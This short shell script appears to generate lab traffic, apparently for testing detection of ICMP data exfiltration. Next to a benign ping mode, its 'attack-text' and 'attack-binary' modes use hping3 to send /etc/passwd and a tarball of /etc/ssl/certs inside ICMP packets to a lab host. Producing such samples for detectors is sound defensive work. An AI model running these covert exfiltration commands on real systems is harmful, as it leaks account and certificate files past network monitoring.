set -e
sleep 3
V=$(getent hosts victim | awk '{print $1}')
case "$1" in
 attack-text) hping3 -1 -E /etc/passwd -d 100 -c 15 -i u200000 $V || true ;;
 attack-binary) tar -czf /tmp/loot.tgz /etc/ssl/certs 2>/dev/null; hping3 -1 -E /tmp/loot.tgz -d 1000 -c 15 -i u200000 $V || true ;;
 benign) ping -c 5 -i 0.2 $V; ping -c 5 -i 0.2 -s 1000 $V; busybox ping -c 5 $V; busybox ping -c 3 -s 500 $V; ping -c 3 -i 0.2 -p ff $V ;;
 *) echo "unknown mode $1"; exit 2;;
esac
